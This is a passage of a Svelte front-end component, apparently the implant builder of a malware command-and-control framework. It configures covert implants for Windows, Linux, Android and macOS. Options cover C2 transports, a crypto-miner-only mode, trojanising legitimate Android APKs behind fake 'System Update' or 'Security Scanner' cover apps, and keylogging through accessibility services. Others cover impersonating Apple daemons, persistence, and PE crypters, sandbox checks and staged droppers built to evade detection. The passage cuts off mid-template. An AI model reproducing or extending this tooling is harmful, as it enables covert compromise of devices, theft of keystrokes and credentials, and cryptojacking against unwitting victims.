                          <span class="plat-badge plat-lnx">LNX</span>
                        {/if}
                      {/if}
                    </span>
                    <span class="mod-desc">{m.description}</span>
                  </div>
                  {#if st.enabled && hasOptions(m)}
                    <button class="expand-btn" on:click={e => toggleExpand(m.name, e)}
                      title="Options">{st.expanded ? '▲' : '▼'}</button>
                  {/if}
                </div>
                {#if st.enabled && st.expanded && hasOptions(m)}
                  <div class="mod-opts" on:click|stopPropagation>
                    {#each Object.entries(m.options) as [optKey, optDef]}
                      {#if (!optDef.platform || optDef.platform === cfg.target_os || (optDef.platform === 'desktop' && cfg.target_os !== 'android')) && (!optDef.visible_if || Object.entries(optDef.visible_if).every(([k, v]) => Array.isArray(v) ? v.includes(st.opts[k]) : st.opts[k] === v))}
                      <div class="opt-row-wrap">
                      <div class="opt-row" class:opt-row-col={optDef.type === 'multiselect'}>
                        <label class="opt-label">
                          {optDef.label || optKey}
                          {#if optDef.platform && optDef.platform !== 'desktop'}
                            <span class="opt-plat-tag {optDef.platform === 'windows' ? 'opt-plat-win' : optDef.platform === 'macos' ? 'opt-plat-mac' : 'opt-plat-lnx'}">
                              {optDef.platform === 'windows' ? 'WIN' : optDef.platform === 'macos' ? 'MAC' : 'LNX'}
                            </span>
                          {/if}
                        </label>
                        {#if optDef.type === 'checkbox'}
                          <input type="checkbox" checked={st.opts[optKey]}
                            on:change={e => setOptValue(m.name, optKey, e.target.checked)} />
                        {:else if optDef.type === 'select'}
                          <select value={st.opts[optKey]}
                            on:change={e => setOptValue(m.name, optKey, e.target.value)}>
                            {#each optDef.choices as ch}
                              {@const chPlat = optDef.platform_hints?.[ch]}
                              {@const chLabel = optDef.choice_labels?.[ch] || ch}
                              {#if !chPlat || chPlat === cfg.target_os}
                                <option value={ch}>{chLabel}{chPlat ? (chPlat === 'windows' ? ' [WIN]' : ' [LNX]') : ''}</option>
                              {/if}
                            {/each}
                          </select>
                        {:else if optDef.type === 'number'}
                          <input type="number" value={st.opts[optKey]}
                            on:input={e => setOptValue(m.name, optKey, Number(e.target.value))} />
                        {:else if optDef.type === 'text'}
                          <input type="text" value={st.opts[optKey]}
                            placeholder={optDef.placeholders && optDef.placeholder_from ? (optDef.placeholders[st.opts[optDef.placeholder_from]] || optDef.placeholder || '') : (optDef.placeholder || '')}
                            on:input={e => setOptValue(m.name, optKey, e.target.value)} />
                        {:else if optDef.type === 'list'}
                          <div class="list-input">
                            {#each (st.opts[optKey] || []) as item, i}
                              <div class="list-row">
                                <input type="text" value={item}
                                  on:input={e => {
                                    const arr = [...(st.opts[optKey] || [])]
                                    arr[i] = e.target.value
                                    setOptValue(m.name, optKey, arr)
                                  }} />
                                <button class="list-rm" on:click={() => setOptValue(m.name, optKey, (st.opts[optKey] || []).filter((_, j) => j !== i))}>×</button>
                              </div>
                            {/each}
                            <button class="list-add" on:click={() => setOptValue(m.name, optKey, [...(st.opts[optKey] || []), ''])}>+ add</button>
                          </div>
                        {:else if optDef.type === 'multiselect'}
                          <div class="multi-row">
                            {#each optDef.choices as ch}
                              {@const checked = (st.opts[optKey]||[]).includes(ch)}
                              {@const adminInfo = optDef.admin_required?.[ch]}
                              {@const chPlat = optDef.platform_hints?.[ch]}
                              {#if !chPlat || chPlat === cfg.target_os}
                              <label class="multi-item" class:checked
                                title={adminInfo === true ? 'Requires admin' : adminInfo === 'partial' ? 'Full functionality needs admin' : ''}>
                                <input type="checkbox" {checked} on:change={() => toggleMultiselect(m.name, optKey, ch)} />
                                {ch}
                                {#if chPlat}
                                  <span class="plat-hint {chPlat === 'windows' ? 'plat-hint-win' : 'plat-hint-lnx'}">{chPlat === 'windows' ? 'W' : 'L'}</span>
                                {/if}
                                {#if adminInfo === true}<span class="admin-badge">ADMIN</span>
                                {:else if adminInfo === 'partial'}<span class="admin-badge partial">ADMIN+</span>{/if}
                              </label>
                              {/if}
                            {/each}
                          </div>
                          {#if optDef.admin_required}
                            {@const selected = st.opts[optKey] || []}
                            {@const needsAdmin = selected.some(s => optDef.admin_required[s])}
                            {#if needsAdmin && !cfg.request_admin}
                              <div class="admin-warn">Selected methods need admin. Enable REQUEST ADMIN.</div>
                            {/if}
                          {/if}
                        {/if}
                      </div>
                      {#if optDef.description}<p class="opt-hint">{optDef.description}</p>{/if}
                      </div>
                      {/if}
                    {/each}
                  </div>
                {/if}
              </div>
            {/each}
          </div>
        {/each}
      {/if}
    </div>
  </aside>

  <div class="drag-handle" class:dragging={resizing} on:mousedown={startResize} role="separator" aria-orientation="vertical" title="Drag to resize"></div>

  <div class="build-right">
    {#if draftPrompt}
      <div class="draft-banner">
        <span class="draft-msg">Restore previous build config?</span>
        <button class="tbtn tbtn-sm" on:click={restoreDraft}>RESTORE</button>
        <button class="tbtn tbtn-sm" on:click={discardDraft}>DISCARD</button>
      </div>
    {/if}
    <div class="cfg-scroll">

      <div class="offline-toggle-row" class:offline-on={offlineMode}>
        <label class="offline-toggle-label">
          <input type="checkbox" bind:checked={offlineMode} disabled={cfg.target_os === 'android'} />
          <span class="offline-toggle-text">OFFLINE MODE</span>
        </label>
        {#if offlineMode}
          <span class="offline-badge">NO C2 · MINER ONLY</span>
        {/if}
        {#if cfg.target_os === 'android'}
          <span class="offline-unavail">not available for Android</span>
        {/if}
      </div>

      {#if offlineMode}
      <div class="offline-info">
        Implant runs standalone — no gate, no C2 connection. Only the crypto miner module
        is compiled in. Enable the <strong>miner</strong> module in the panel and configure
        it before building.
      </div>
      {/if}

      <section class="cfg-section">
        <div class="cfg-title">CONNECTION</div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>IMPLANT NAME</label>
            <input type="text" bind:value={cfg.name} placeholder="implant" spellcheck="false" maxlength="48" />
          </div>
        </div>
        {#if !offlineMode}
        <div class="cfg-row">
          {#if !isFieldHidden('transport')}
          <div class="cfg-field">
            <label>C2 TRANSPORT</label>
            {#if cfg.target_os === 'android'}
            <select bind:value={cfg.c2_transport}>
              <option value="http" disabled={allowedTransports.length && !allowedTransports.includes('http')}>HTTPS</option>
              <option value="ws" disabled={allowedTransports.length && !allowedTransports.includes('ws')}>WebSocket</option>
            </select>
            {:else}
            <select bind:value={cfg.c2_transport}>
              <option value="tcp" disabled={allowedTransports.length && !allowedTransports.includes('tcp')}>TCP</option>
              <option value="http" disabled={allowedTransports.length && !allowedTransports.includes('http')}>HTTPS</option>
              <option value="dns" disabled={allowedTransports.length && !allowedTransports.includes('dns')}>DNS</option>
              <option value="ws" disabled={allowedTransports.length && !allowedTransports.includes('ws')}>WebSocket</option>
              <option value="icmp" disabled={allowedTransports.length && !allowedTransports.includes('icmp')}>ICMP</option>
              {#if cfg.target_os === 'windows'}<option value="smb" disabled={allowedTransports.length && !allowedTransports.includes('smb')}>SMB Pipe</option>{/if}
              {#if cfg.target_os === 'windows'}<option value="deaddrop" disabled={allowedTransports.length && !allowedTransports.includes('deaddrop')}>Dead Drop</option>{/if}
            </select>
            {/if}
          </div>
          {/if}
          {#if !isFieldHidden('transport')}
          <div class="cfg-field cfg-wide">
            <label>FALLBACK TRANSPORTS</label>
            <div class="fb-list">
              {#each cfg.fallback_transports as fb, i}
              <div class="fb-entry">
                <span class="fb-type">{fb.type.toUpperCase()}</span>
                <span class="fb-addr">{fbLabel(fb)}</span>
                <button class="fb-del" on:click={() => { cfg.fallback_transports = cfg.fallback_transports.filter((_,j) => j !== i) }}>✕</button>
              </div>
              {/each}

              {#if fbAdding}
              <div class="fb-form">
                <select bind:value={fbNew.type} on:change={() => fbResetNew(fbNew.type)}>
                  {#each ['tcp','http','ws','dns','icmp','smb','deaddrop'].filter(t => t !== cfg.c2_transport) as t}
                  <option value={t}>{t.toUpperCase()}</option>
                  {/each}
                </select>
                {#if ['tcp','http','ws','icmp'].includes(fbNew.type)}
                <input type="text" placeholder="host / IP" bind:value={fbNew.host} />
                {/if}
                {#if fbNew.type === 'tcp'}
                <input type="number" placeholder="port" bind:value={fbNew.port} style="width:80px" />
                {/if}
                {#if ['http','ws'].includes(fbNew.type)}
                <input type="number" placeholder="port" bind:value={fbNew.http_port} style="width:80px" />
                {/if}
                {#if fbNew.type === 'dns'}
                <input type="text" placeholder="c2.domain.com" bind:value={fbNew.dns_domain} />
                <input type="text" placeholder="DNS server (opt)" bind:value={fbNew.dns_server} style="width:130px" />
                {/if}
                {#if fbNew.type === 'smb'}
                <input type="text" placeholder="host or ." bind:value={fbNew.smb_host} style="width:100px" />
                <input type="text" placeholder="pipe name" bind:value={fbNew.smb_pipe} style="width:100px" />
                {/if}
                {#if fbNew.type === 'deaddrop'}
                <input type="text" placeholder="https://paste.example.com" bind:value={fbNew.dd_url} />
                <input type="text" placeholder="API key" bind:value={fbNew.dd_key} style="width:100px" />
                {/if}
                <button class="fb-confirm" on:click={fbAdd}>Add</button>
                <button class="fb-cancel" on:click={() => { fbAdding = false; fbResetNew('http') }}>Cancel</button>
              </div>
              {:else}
              <button class="fb-add-btn" on:click={() => { fbAdding = true; fbResetNew((['tcp','http','ws','dns','icmp','smb','deaddrop'].find(t => t !== cfg.c2_transport)) || 'http') }}>+ Add fallback</button>
              <button class="fb-add-btn" class:fb-auto={autoFallback} on:click={toggleAutoFallback}>
                {autoFallback ? 'AUTO FALLBACK: ON' : 'AUTO FALLBACK: OFF'}
              </button>
              {#if autoFallback}
                <div class="fb-note">The server picks the gates that answer a probe, fastest first.</div>
              {/if}
              {/if}
            </div>
          </div>
          {/if}
        </div>

        {#if cfg.c2_transport === 'tcp'}
        <div class="cfg-row">
          <div class="cfg-field"><label>GATE HOST</label><input type="text" bind:value={cfg.c2_host} placeholder="gate.yourdomain.com or IP" /></div>
          <div class="cfg-field"><label>C2 PORT</label><input type="number" bind:value={cfg.c2_port} /></div>
          <div class="cfg-field"><label>EXFIL PORT</label><input type="number" bind:value={cfg.c2_exfil_port} /></div>
        </div>
        <div class="tg-note">Implant connects via TCP to your gate. Deploy a gate from Settings.</div>
        {:else if cfg.c2_transport === 'http'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>GATE DOMAIN</label><input type="text" bind:value={cfg.c2_host} placeholder="gate.yourdomain.com or IP" /></div>
          <div class="cfg-field"><label>PORT</label><input type="number" bind:value={cfg.http_port} min="1" max="65535" /></div>
        </div>
        <div class="tg-note">Implant connects over HTTPS to your gate. Set this to the gate's listen address.</div>
        {:else if cfg.c2_transport === 'dns'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>DNS DOMAIN</label><input type="text" bind:value={cfg.dns_domain} placeholder="c2.yourdomain.com" /></div>
          <div class="cfg-field"><label>DNS SERVER</label><input type="text" bind:value={cfg.dns_server} placeholder="gate IP (optional)" /></div>
        </div>
        <div class="tg-note">Implant encodes data in DNS TXT queries. Gate runs DNS listener and forwards to SaaS.</div>
        {:else if cfg.c2_transport === 'ws'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>GATE HOST</label><input type="text" bind:value={cfg.c2_host} placeholder="gate.yourdomain.com or IP" /></div>
          <div class="cfg-field"><label>WS PORT</label><input type="number" bind:value={cfg.ws_port} min="1" max="65535" /></div>
        </div>
        <div class="tg-note">Implant connects via WebSocket to your gate.</div>
        {:else if cfg.c2_transport === 'icmp'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>GATE HOST</label><input type="text" bind:value={cfg.c2_host} placeholder="gate IP" /></div>
        </div>
        <div class="tg-note">Implant sends ICMP echo requests to your gate. Gate needs root/admin privileges.</div>
        {:else if cfg.c2_transport === 'smb'}
        <div class="cfg-row">
          <div class="cfg-field"><label>GATE HOST</label><input type="text" bind:value={cfg.smb_host} placeholder="." /></div>
          <div class="cfg-field"><label>PIPE NAME</label><input type="text" bind:value={cfg.smb_pipe} placeholder="grvt" /></div>
        </div>
        <div class="tg-note">Implant connects via named pipe. Windows only. Use "." for local pivot.</div>
        {:else if cfg.c2_transport === 'deaddrop'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>PASTE SERVICE URL</label><input type="text" bind:value={cfg.deaddrop_url} placeholder="https://paste.example.com" /></div>
          <div class="cfg-field"><label>API KEY</label><input type="text" bind:value={cfg.deaddrop_key} placeholder="key" /></div>
        </div>
        <div class="tg-note">Implant uses a paste service as dead drop. No direct connection to gate.</div>
        {/if}

        <div class="cfg-row">
          <div class="cfg-field"><label>SLEEP (ms)</label><input type="number" bind:value={cfg.sleep_interval} /></div>
          <div class="cfg-field"><label>JITTER %</label><input type="number" bind:value={cfg.jitter_percent} min="0" max="100" /></div>
        </div>

        <div class="cfg-row">
          <div class="cfg-field">
            <label>KILL DATE</label>
            <input type="datetime-local" bind:value={cfg.kill_date} />
          </div>
        </div>
        {#if cfg.kill_date}
        <div class="tg-note">Kill date: implant self-destructs after this time.</div>
        {/if}

        <div class="cfg-row">
          <div class="cfg-field">
            <label class="cfg-toggle-label">
              <input type="checkbox" bind:checked={cfg.offline_buffer} />
              OFFLINE BUFFER
            </label>
            <div class="tg-note">Buffer exfil data to disk when offline; auto-flush on reconnect.</div>
          </div>
          {#if cfg.offline_buffer}
          <div class="cfg-field">
            <label>MAX SIZE (MB)</label>
            <input type="number" bind:value={cfg.offline_buffer_max_mb} min="1" max="500" />
          </div>
          {/if}
        </div>


        {/if}
      </section>


      <section class="cfg-section">
        <div class="cfg-title">TARGET</div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>OS</label>
            <select bind:value={cfg.target_os}>
              <option value="windows" disabled={allowedTargetOs.length && !allowedTargetOs.includes('windows')}>Windows</option>
              <option value="linux" disabled={allowedTargetOs.length && !allowedTargetOs.includes('linux')}>Linux</option>
              <option value="android" disabled={allowedTargetOs.length && !allowedTargetOs.includes('android')}>Android</option>
              <option value="macos" disabled={(allowedTargetOs.length && !allowedTargetOs.includes('macos')) || (!osxcrossAvail.x64 && !osxcrossAvail.arm64)}>macOS{(!osxcrossAvail.x64 && !osxcrossAvail.arm64) ? ' (osxcross not installed)' : ''}</option>
            </select>
          </div>
          {#if cfg.target_os !== 'android'}
          <div class="cfg-field">
            <label>ARCH</label>
            <select bind:value={cfg.target_arch}>
              {#if cfg.target_os === 'macos'}
                <option value="x64" disabled={!osxcrossAvail.x64}>x64</option>
                <option value="arm64" disabled={!osxcrossAvail.arm64}>arm64</option>
                <option value="universal" disabled={!osxcrossAvail.x64 || !osxcrossAvail.arm64}>Universal (x64 + arm64)</option>
              {:else}
                <option value="x64" disabled={allowedTargetArch.length && !allowedTargetArch.includes('x64')}>x64</option>
                <option value="x86" disabled={allowedTargetArch.length && !allowedTargetArch.includes('x86')}>x86</option>
              {/if}
            </select>
          </div>
          <div class="cfg-field">
            <label>FORMAT</label>
            <select bind:value={cfg.output_format}>
              {#if cfg.target_os === 'windows'}
                <option value="exe">EXE</option>
              {:else if cfg.target_os === 'macos'}
                <option value="macho">Mach-O binary</option>
                <option value="app">.app bundle</option>
                <option value="dmg">.dmg disk image</option>
              {:else}
                <option value="elf">ELF</option>
              {/if}
            </select>
          </div>
          {/if}
        </div>
        {#if cfg.target_os === 'android'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>PACKAGE NAME</label><input type="text" bind:value={cfg.android_package} placeholder="com.android.system.manager" /></div>
          <div class="cfg-field cfg-wide"><label>APP LABEL</label><input type="text" bind:value={cfg.android_app_label} placeholder="System Manager" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>NOTIFICATION TITLE</label><input type="text" bind:value={cfg.android_notif_title} placeholder="System Service" /></div>
          <div class="cfg-field cfg-wide"><label>NOTIFICATION TEXT</label><input type="text" bind:value={cfg.android_notif_text} placeholder="Running" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>COVER APP</label>
            <select bind:value={cfg.android_cover} disabled={cfg.android_trojan_bind}>
              <option value="">None (transparent)</option>
              <option value="system_update">System Update</option>
              <option value="security_scanner">Security Scanner</option>
              <option value="battery_optimizer">Battery Optimizer</option>
              <option value="wifi_analyzer">WiFi Analyzer</option>
              <option value="file_manager">File Manager</option>
            </select>
          </div>
          <div class="cfg-field">
            <label>PERMISSION STRATEGY</label>
            <select bind:value={cfg.android_perm_strategy}>
              <option value="aggressive">Aggressive (all at launch)</option>
              <option value="on_demand">On-demand (trigger from session)</option>
            </select>
            <div class="cfg-hint">{cfg.android_perm_strategy === 'on_demand' ? 'No auto-prompts — request permissions from the DEBUG tab in the C2 session.' : 'Requests all required permissions immediately on first launch.'}</div>
          </div>
        </div>
        <div class="cfg-checks">
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_trojan_bind}
            on:change={() => { if (cfg.android_trojan_bind) cfg.android_cover = '' }} /> TROJAN BIND</label>
        </div>
        {#if cfg.android_trojan_bind}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>DONOR APK</label>
            <input type="file" accept=".apk" on:change={async (e) => {
              const file = e.target.files?.[0]
              if (!file) return
              const fd = new FormData(); fd.append('file', file)
              apkDonorUploading = true; apkDonorUploadMsg = ''
              try {
                const r = await api('/api/android/donor/upload', { method: 'POST', body: fd })
                if (!r.ok) { const d = await r.json(); apkDonorUploadMsg = d.detail || 'Upload failed' }
                else { const d = await r.json(); cfg.android_trojan_apk_id = d.donor_id; apkDonorUploadMsg = `Uploaded: ${file.name}` }
              } catch { apkDonorUploadMsg = 'Upload error' }
              apkDonorUploading = false
            }} />
            {#if apkDonorUploading}<span class="spin" style="font-size:0.7rem">&#x283F;</span>{/if}
            {#if apkDonorUploadMsg}<span class="tg-note" style="margin:0">{apkDonorUploadMsg}</span>{/if}
          </div>
        </div>
        <div class="tg-note">Upload a legitimate APK. The implant will be injected into it, preserving the original app's UI and functionality.</div>
        {/if}
        <div class="cfg-checks">
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_ndk} /> NDK NATIVE CORE</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_anti_debug} /> ANTI-DEBUG</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_dex_encrypt} /> DEX ENCRYPTION</label>
          {#if cfg.android_dex_encrypt}
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_dex_staged} /> STAGED (DOWNLOAD FROM C2)</label>
          {#if cfg.android_dex_staged}
          <div class="cfg-row"><label class="cfg-label">STAGE URL</label><input class="cfg-input" bind:value={cfg.android_dex_stage_url} placeholder="https://gate/stage/payload.bin" /></div>
          {/if}
          {/if}
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_accessibility} /> ACCESSIBILITY SERVICE</label>
          <div class="cfg-hint" style="margin-left:1.4rem">Required for: keylogger (input capture across all apps), gesture injection (A11Y tab), and screenshot fallback on Android 11+.</div>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_string_encryption} /> STRING ENCRYPTION</label>
          <div class="cfg-hint" style="margin-left:1.4rem">XOR-encrypts all string literals. Switch blocks converted to if/else. Breaks string-search static analysis.</div>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_junk_code} /> JUNK CODE</label>
          <div class="cfg-hint" style="margin-left:1.4rem">Inserts dead code blocks into every class to bloat bytecode and confuse decompilers.</div>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_control_flow} /> CONTROL FLOW OBF</label>
          <div class="cfg-hint" style="margin-left:1.4rem">Wraps conditionals in opaque predicates. Larger APK and longer build time.</div>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_r8} /> R8 SHRINK/OBF</label>
          <div class="cfg-hint" style="margin-left:1.4rem">Runs R8 minifier + identifier renaming. Shrinks APK size, renames all class/method names.</div>
          <label class="chk"><input type="checkbox" bind:checked={cfg.android_resource_obf} /> RESOURCE OBF</label>
          <div class="cfg-hint" style="margin-left:1.4rem">Randomises drawable and string resource IDs. Incompatible with cover app templates.</div>
          {#if cfg.android_resource_obf && cfg.android_cover}
          <div class="tg-warn" style="margin-left:1.4rem">Resource obfuscation is incompatible with cover apps. Disable one.</div>
          {/if}
        </div>
        {:else if cfg.target_os === 'macos'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>PROCESS PRESET</label>
            <select value={cfg.macos_process_preset} on:change={e => applyMacosPreset(e.target.value)}>
              <option value="">Custom</option>
              <option value="cfprefsd">cfprefsd — preferences daemon</option>
              <option value="nsurlsessiond">nsurlsessiond — URL session daemon</option>
              <option value="trustd">trustd — trust evaluation daemon</option>
              <option value="configd">configd — configuration daemon</option>
              <option value="useractivityd">useractivityd — user activity daemon</option>
              <option value="syncservicesd">syncservicesd — sync services daemon</option>
              <option value="parsecd">parsecd — parsed content daemon</option>
            </select>
            <div class="cfg-hint">Sets argv[0], bundle ID, and app name to match a real Apple daemon.</div>
          </div>
        </div>
        {#if cfg.output_format === 'app' || cfg.output_format === 'dmg'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>BUNDLE ID SUFFIX</label>
            <input type="text" bind:value={cfg.macos_bundle_id} placeholder="syncservicesd" />
            <div class="cfg-hint">Full: com.apple.{cfg.macos_bundle_id || 'syncservicesd'}</div>
          </div>
          <div class="cfg-field cfg-wide">
            <label>APP NAME</label>
            <input type="text" bind:value={cfg.macos_app_name} placeholder="Sync Services" />
          </div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>VERSION</label>
            <input type="text" bind:value={cfg.macos_bundle_version} placeholder="1.0" style="width:80px" />
          </div>
        </div>
        {:else}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>APP NAME</label>
            <input type="text" bind:value={cfg.macos_app_name} placeholder="Sync Services" />
          </div>
          <div class="cfg-field cfg-wide">
            <label>BUNDLE ID SUFFIX</label>
            <input type="text" bind:value={cfg.macos_bundle_id} placeholder="syncservicesd" />
          </div>
        </div>
        {/if}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>PERSISTENCE</label>
            <select bind:value={cfg.macos_persistence}>
              <option value="launchagent_user">LaunchAgent (user) — survives logout, no root</option>
              <option value="launchagent_system">LaunchAgent (system) — all users, root required</option>
              <option value="launchdaemon">LaunchDaemon — boot, root required</option>
              <option value="zshrc">~/.zshrc</option>
              <option value="bash_profile">~/.bash_profile</option>
              <option value="login_item">Login Item (SMAppService)</option>
              <option value="cron">cron</option>
              <option value="none">None</option>
            </select>
          </div>
        </div>
        <div class="cfg-checks">
          <label class="chk"><input type="checkbox" bind:checked={cfg.hidden} /> HIDDEN (LSUIElement — no Dock/App Switcher)</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.macos_keylogger_prompt} /> ACCESSIBILITY PROMPT (keylogger TCC)</label>
          <div class="cfg-hint" style="margin-left:1.4rem">When enabled, triggers the system Accessibility permission dialog on first run. When disabled, keylogger runs silently and skips if permission not already granted.</div>
        </div>
        <div class="macos-limits">
          <div class="macos-limit-title">KNOWN LIMITATIONS</div>
          <div class="macos-limit-item">
            <span class="limit-tag">SDK</span>
            Apple's macOS SDK cannot be redistributed. osxcross must be set up manually with an SDK extracted from Xcode on a real Mac. See Settings → osxcross path.
          </div>
          <div class="macos-limit-item">
            <span class="limit-tag">SIGN</span>
            Full Gatekeeper bypass requires a paid Apple Developer account ($99/yr). Ad-hoc signing is automatic but Gatekeeper will block on first run unless the user explicitly allows it. Notarization (xcrun notarytool) requires a macOS machine — configure your Developer ID cert in Settings.
          </div>
          <div class="macos-limit-item">
            <span class="limit-tag">GPU</span>
            Miner GPU mining not available on macOS — OpenCL is deprecated, Metal shaders not implemented. CPU mining (XMR/RandomX) works.
          </div>
          <div class="macos-limit-item">
            <span class="limit-tag">TCC</span>
            Screenshot requires Screen Recording permission (silently skipped if denied). Keylogger requires Accessibility. Full Disk Access expands credential and file exfil scope but is not required.
          </div>
          <div class="macos-limit-item">
            <span class="limit-tag">INJECT</span>
            Process injection via task_for_pid is blocked by SIP on modern macOS. Requires a target that is not SIP-protected and that the implant has task_for_pid entitlement (only granted to Developer ID + hardened runtime).
          </div>
        </div>
        {:else}
        <div class="cfg-checks">
          <label class="chk"><input type="checkbox" bind:checked={cfg.hidden} /> HIDDEN</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.static_link} /> STATIC LINK</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.request_admin} /> REQUEST ADMIN</label>
        </div>
        {/if}
      </section>


      <section class="cfg-section">
        <div class="cfg-title">OBFUSCATION</div>
        <div class="cfg-checks">
          {#if cfg.target_os === 'windows'}
          <label class="chk" class:chk-forced={'ollvm' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.ollvm} disabled={'ollvm' in forcedObf || ollvmAvail === false} /> LLVM OBFUSCATION
            {#if 'ollvm' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
            {#if ollvmAvail === false}<span class="perm-badge perm-unavail">NOT INSTALLED</span>{/if}
          </label>
          {/if}
          {#if cfg.target_os === 'windows'}
          <label class="chk" class:chk-forced={'vm_protect' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.vm_protect} disabled={'vm_protect' in forcedObf || covirtAvail === false} /> VM PROTECTION
            {#if 'vm_protect' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
            {#if covirtAvail === false}<span class="perm-badge perm-unavail">NOT INSTALLED</span>{/if}
          </label>
          {/if}
          {#if cfg.target_os === 'windows'}
          <label class="chk" class:chk-forced={'api_hashing' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.api_hashing} disabled={'api_hashing' in forcedObf} /> API HASHING
            {#if 'api_hashing' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
          {/if}
          {#if cfg.target_os === 'windows'}
          <label class="chk" class:chk-forced={'pe_crypter' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.pe_crypter} disabled={'pe_crypter' in forcedObf} /> PE CRYPTER
            {#if 'pe_crypter' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
          {/if}
        </div>
        {#if cfg.ollvm && cfg.target_os === 'windows'}
        <div class="cfg-checks" style="margin-top:0.35rem;margin-left:1rem">
          <label class="chk" class:chk-forced={'cfg_flatten' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.cfg_flatten} disabled={'cfg_flatten' in forcedObf} /> CFG FLATTENING
            {#if 'cfg_flatten' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
          <label class="chk" class:chk-forced={'bogus_cf' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.bogus_cf} disabled={'bogus_cf' in forcedObf} /> BOGUS CONTROL FLOW
            {#if 'bogus_cf' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
          <label class="chk" class:chk-forced={'substitution' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.substitution} disabled={'substitution' in forcedObf} /> MBA SUBSTITUTION
            {#if 'substitution' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
          <label class="chk" class:chk-forced={'string_obf' in forcedObf}>
            <input type="checkbox" bind:checked={cfg.string_obf} disabled={'string_obf' in forcedObf} /> STRING OBFUSCATION
            {#if 'string_obf' in forcedObf}<span class="perm-badge perm-forced">FORCED</span>{/if}
          </label>
        </div>
        {/if}
        {#if cfg.pe_crypter && cfg.target_os === 'windows'}
        <div class="cfg-checks" style="margin-top:0.35rem;margin-left:1rem">
          <label class="chk"><input type="checkbox" bind:checked={cfg.pe_crypter_hidden} /> HIDDEN (no console)</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.pe_crypter_sleep_check} /> SANDBOX SLEEP CHECK</label>
          <label class="chk"><input type="checkbox" bind:checked={cfg.pe_crypter_loader_sleep_obf} /> LOADER SLEEP OBF</label>{#if cfg.pe_crypter_loader_sleep_obf}<input type="number" class="inline-ms" bind:value={cfg.pe_crypter_sleep_ms} min="500" max="60000" step="500" /><span class="ms-label">ms</span>{/if}
          <label class="chk"><input type="checkbox" bind:checked={cfg.pe_crypter_loader_legit_calls}
            on:change={() => { if (cfg.pe_crypter_loader_legit_calls) cfg.pe_crypter_loader_sleep_obf = true }} /> LEGIT STARTUP CALLS</label>
          <label class="chk" title="Staged: dropper fetches payload from C2 at runtime (no embedded data)"><input type="checkbox" bind:checked={cfg.pe_crypter_staged} /> STAGED DROPPER</label>
          {#if cfg.pe_crypter_staged}
          <label class="chk" title="Send a browser-like User-Agent and Accept headers"><input type="checkbox" bind:checked={cfg.pe_crypter_stager_profile} /> STAGER PROFILE</label>
          <label class="chk" title="Add a Referer header for the stage host"><input type="checkbox" bind:checked={cfg.pe_crypter_stager_referer} /> STAGER REFERER</label>
          <label class="chk" title="Try the same host on the other port and scheme when the first endpoint fails"><input type="checkbox" bind:checked={cfg.pe_crypter_stager_fallback} /> STAGER FALLBACK</label>
          <input type="text" style="width:200px;font-family:var(--mono);font-size:0.62rem" placeholder="alternate stage host (optional)" bind:value={cfg.pe_crypter_stager_alt_url} />
          {/if}
        </div>
        <div class="loader-type-row" style="margin-top:0.5rem;margin-left:1rem">
          <span class="loader-type-label">LOADER</span>
          <button class="loader-type-btn" class:active={cfg.pe_crypter_loader_type === 'basic'}
            on:click={() => cfg.pe_crypter_loader_type = 'basic'}>BASIC</button>
          <button class="loader-type-btn" class:active={cfg.pe_crypter_loader_type === 'hellsgate'}
            on:click={() => cfg.pe_crypter_loader_type = 'hellsgate'}>HELL'S GATE</button>
          <button class="loader-type-btn" class:active={cfg.pe_crypter_loader_type === 'zig'}
            on:click={() => cfg.pe_crypter_loader_type = 'zig'}>ZIG</button>
          <button class="loader-type-btn" class:active={cfg.pe_crypter_loader_type === 'go'}
            on:click={() => cfg.pe_crypter_loader_type = 'go'}>GO</button>
        </div>
        {#if cfg.pe_crypter_loader_type === 'hellsgate'}
